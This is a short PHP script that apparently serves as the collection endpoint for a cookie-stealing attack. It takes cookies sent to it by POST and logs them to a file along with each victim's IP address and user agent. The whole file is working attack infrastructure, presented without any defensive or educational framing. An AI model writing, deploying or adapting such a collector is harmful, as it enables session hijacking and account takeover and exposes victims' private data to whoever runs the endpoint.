<?php
$logFile = "cookies.txt";

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $data = json_decode(file_get_contents('php://input'), true);
    
    if ($data && isset($data['cookies'])) {
        $ip = $_SERVER['REMOTE_ADDR'];
        $ua = $_SERVER['HTTP_USER_AGENT'];
        $timestamp = date('Y-m-d H:i:s');
        
        $logEntry = "[$timestamp] IP: $ip\nUser Agent: $ua\nCookies:\n" . print_r($data['cookies'], true) . "\n------------------------\n";
        
        file_put_contents($logFile, $logEntry, FILE_APPEND);
        echo "Logged successfully!";
    } else {
        http_response_code(400);
        echo "Invalid data";
    }
}
?>